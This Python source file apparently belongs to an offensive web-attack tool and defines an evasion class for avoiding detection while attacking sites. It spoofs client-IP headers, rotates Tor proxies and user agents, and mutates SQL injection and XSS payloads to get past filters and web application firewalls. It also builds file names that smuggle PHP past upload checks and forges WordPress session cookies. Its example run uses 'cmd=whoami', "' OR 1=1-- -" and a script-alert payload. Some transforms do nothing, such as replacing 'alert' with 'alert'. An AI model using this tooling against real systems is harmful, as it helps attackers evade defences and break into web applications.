"""
Advanced Evasion Techniques Module
"""
import random
import time
import base64
import hashlib
from urllib.parse import quote, unquote

class AdvancedEvasion:
    """Collection of advanced evasion techniques"""
    
    @staticmethod
    def user_agent_rotation():
        """Smart user agent rotation with realistic patterns"""
        ua = [
            # Windows 10/11
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/121.0',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Edge/120.0.0.0 Safari/537.36',
            
            # macOS
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
            
            # Linux
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
            'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/121.0',
            
            # Mobile
            'Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1',
            'Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36',
        ]
        
        return ua[random.randint(0, len(ua)-1)]
    
    @staticmethod
    def request_delay():
        """Intelligent request delay"""
        # Random delays between 0.5 and 5 seconds
        delay = random.uniform(0.5, 5.0)
        time.sleep(delay)
    
    @staticmethod
    def ip_spoofing():
        """Generate fake IP headers"""
        ips = [
            f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}",
            f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}",
            f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}",
        ]
        
        headers = {
            'X-Forwarded-For': random.choice(ips),
            'X-Originating-IP': random.choice(ips),
            'X-Remote-IP': random.choice(ips),
            'X-Client-IP': random.choice(ips),
            'True-Client-IP': random.choice(ips),
        }
        return headers
    
    @staticmethod
    def payload_obfuscation(payload):
        """Obfuscate payload using multiple techniques"""
        techniques = [
            # URL encoding
            lambda x: quote(x),
            # Double URL encoding
            lambda x: quote(quote(x)),
            # Base64 encoding
            lambda x: base64.b64encode(x.encode()).decode(),
            # Hex encoding
            lambda x: ''.join([f'%{ord(c):02x}' for c in x]),
            # Unicode encoding
            lambda x: ''.join([f'%u{ord(c):04x}' for c in x]),
            # UTF-8 encoding
            lambda x: x.encode('utf-8').hex(),
        ]
        
        # Apply multiple techniques
        for _ in range(random.randint(1, 3)):
            payload = random.choice(techniques)(payload)
        
        return payload
    
    @staticmethod
    def sql_injection_evasion(payload):
        """Evade SQL injection detection"""
        evasion_techniques = [
            # Comment injection
            lambda x: x.replace(' ', '/*!50000*/'),
            lambda x: x.replace(' ', '/*!50100*/'),
            lambda x: x.replace(' ', '/*!50200*/'),
            
            # Case variation
            lambda x: ''.join([c.upper() if random.random() > 0.5 else c.lower() for c in x]),
            
            # White space variation
            lambda x: x.replace(' ', '+'),
            lambda x: x.replace(' ', '%09'),
            lambda x: x.replace(' ', '%0A'),
            lambda x: x.replace(' ', '%0D'),
            
            # Character encoding
            lambda x: x.replace("'", "%27"),
            lambda x: x.replace('"', '%22'),
            
            # Null byte injection
            lambda x: x.replace(' ', '%00 '),
        ]
        
        # Apply random evasion techniques
        for _ in range(random.randint(1, 3)):
            payload = random.choice(evasion_techniques)(payload)
        
        return payload
    
    @staticmethod
    def xss_evasion(payload):
        """Evade XSS detection"""
        xss_techniques = [
            # JavaScript encoding
            lambda x: x.replace('<', '&lt;').replace('>', '&gt;'),
            lambda x: x.replace('<', '\\x3c').replace('>', '\\x3e'),
            lambda x: x.replace('<', '\\u003c').replace('>', '\\u003e'),
            
            # Event handler obfuscation
            lambda x: x.replace('onerror', 'onerror'),
            lambda x: x.replace('alert', 'alert'),
            lambda x: x.replace('prompt', 'prompt'),
            lambda x: x.replace('confirm', 'confirm'),
            
            # String concatenation
            lambda x: x.replace('alert(1)', 'alert(String.fromCharCode(49))'),
            lambda x: x.replace('alert(1)', 'alert(/1/.source)'),
            lambda x: x.replace('alert(1)', 'alert(1-0)'),
        ]
        
        for _ in range(random.randint(1, 2)):
            payload = random.choice(xss_techniques)(payload)
        
        return payload
    
    @staticmethod
    def file_upload_evasion(filename):
        """Evade file upload restrictions"""
        techniques = [
            # Double extension
            lambda x: f"{x}.jpg",
            lambda x: f"{x}.png",
            lambda x: f"{x}.gif",
            lambda x: f"{x}.txt",
            
            # Null byte injection
            lambda x: f"{x}%00.php",
            lambda x: f"{x}%00.jpg",
            
            # Case manipulation
            lambda x: f"{x}.pHp",
            lambda x: f"{x}.PhP",
            lambda x: f"{x}.pHP",
            
            # Special characters
            lambda x: f"{x}.;.php",
            lambda x: f"{x}.php.",
            lambda x: f"{x}.php.jpg",
        ]
        
        return random.choice(techniques)(filename)
    
    @staticmethod
    def waf_bypass(payload):
        """Bypass WAF detection"""
        waf_techniques = [
            # Fragmented requests
            lambda x: x[:len(x)//2] + '/*' + x[len(x)//2:] + '*/',
            
            # Encoded parameters
            lambda x: x.replace('=', '=%3D'),
            lambda x: x.replace('&', '%26'),
            
            # Duplicate parameters
            lambda x: f"{x}&{x}",
            
            # HTTP parameter pollution
            lambda x: x.replace('=', '=1&'),
            
            # Method swapping
            lambda x: x.replace('GET', 'POST'),
        ]
        
        return random.choice(waf_techniques)(payload)
    
    @staticmethod
    def session_management():
        """Manage session to avoid detection"""
        # Rotate session cookies
        cookies = [
            {'PHPSESSID': hashlib.md5(str(random.random()).encode()).hexdigest()},
            {'wordpress_logged_in': hashlib.md5(str(time.time()).encode()).hexdigest()},
            {'wp-settings-time': str(int(time.time()))},
        ]
        return random.choice(cookies)
    
    @staticmethod
    def proxy_rotation():
        """Return proxy for rotation"""
        proxies = [
            'socks5://127.0.0.1:9050',
            'socks5://127.0.0.1:9150',
            'http://127.0.0.1:8080',
            'https://127.0.0.1:8080',
        ]
        return random.choice(proxies) if random.random() > 0.5 else None
    
    @staticmethod
    def request_pacing():
        """Intelligent request pacing to avoid rate limiting"""
        # Mimic human behavior
        patterns = [
            (0.5, 2.0),  # Normal browsing
            (2.0, 5.0),  # Reading content
            (0.1, 0.3),  # Fast browsing
            (5.0, 10.0), # Idle
        ]
        
        min_delay, max_delay = random.choice(patterns)
        return random.uniform(min_delay, max_delay)
    
    @staticmethod
    def request_randomization():
        """Add randomization to requests"""
        # Random headers to mimic different browsers
        accept = ['text/html', 'application/json', 'application/xml']
        encoding = ['gzip', 'deflate', 'br']
        language = ['en-US', 'en-GB', 'en']
        
        headers = {
            'Accept': random.choice(accept),
            'Accept-Encoding': random.choice(encoding),
            'Accept-Language': random.choice(language),
        }
        
        return headers

# Example usage
if __name__ == "__main__":
    evasion = AdvancedEvasion()
    
    print("User Agent:", evasion.user_agent_rotation())
    print("Delay:", evasion.request_delay())
    print("IP Headers:", evasion.ip_spoofing())
    print("Obfuscated Payload:", evasion.payload_obfuscation("cmd=whoami"))
    print("SQL Evasion:", evasion.sql_injection_evasion("' OR 1=1-- -"))
    print("XSS Evasion:", evasion.xss_evasion("<script>alert(1)</script>"))
